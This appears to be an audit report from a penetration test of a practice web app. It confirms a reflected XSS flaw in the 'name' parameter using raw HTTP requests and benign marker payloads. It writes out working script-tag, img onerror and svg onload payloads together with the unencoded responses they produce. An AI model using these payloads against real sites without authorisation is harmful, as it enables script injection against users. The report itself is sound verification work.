# H3 Audit — Independent Re-test (xss-reflected)

**Hypothesis:** The reflected XSS page at `vulnerabilities/xss_r/` echoes the GET `name` parameter into HTML without encoding, allowing script injection.

**Auditor method:** Independent raw HTTP only. No verifier evidence consulted. Own marker and success criterion.

## Setup

1. `GET /login.php` → extract `user_token`
2. `POST /login.php` with `username=admin&password=password&Login=Login&user_token=...`
3. Session cookie present; security level already `low` (confirmed in page footer)

## Success criterion (chosen before testing)

Response body must contain the exact unescaped HTML:

```html
<script>window.AUDIT_H3_MARKER_88291=1</script>
```

inside the greeting output (not as HTML entities like `&lt;script&gt;`), with `Content-Type: text/html`.

## Independent requests

### Baseline (benign)

```
GET /vulnerabilities/xss_r/?name=AuditorBenign
```

Observed reflection:

```html
<pre>Hello AuditorBenign</pre>
```

### Attack payload (unique auditor marker)

```
GET /vulnerabilities/xss_r/?name=%3Cscript%3Ewindow.AUDIT_H3_MARKER_88291%3D1%3C%2Fscript%3E
Cookie: PHPSESSID=...; security=low
```

**Response:** HTTP 200, `Content-Type: text/html;charset=utf-8`, `X-XSS-Protection: 0`

**Body (greeting line):**

```html
<pre>Hello <script>window.AUDIT_H3_MARKER_88291=1</script></pre>
```

- Marker string present as live markup, not entity-encoded
- No `&lt;script&gt;` encoding of the injected payload

### Corroborating payloads (same endpoint, different syntax)

| Payload | Observed reflection |
|---------|---------------------|
| `<img src=x onerror=document.title='AUDIT_H3_MARKER_88291'>` | `<pre>Hello <img src=x onerror=document.title='AUDIT_H3_MARKER_88291'></pre>` |
| `"><svg/onload=alert(1)>` | `<pre>Hello "><svg/onload=alert(1)></pre>` |

Both also reflected without encoding.

## Verdict

**audited-confirmed.** The `name` GET parameter is written into the HTML response under `<pre>Hello …</pre>` with no output encoding. A browser receiving this document would parse and execute the injected `<script>` (or event-handler) content. Independent reproduction succeeded with auditor-owned marker `AUDIT_H3_MARKER_88291`.
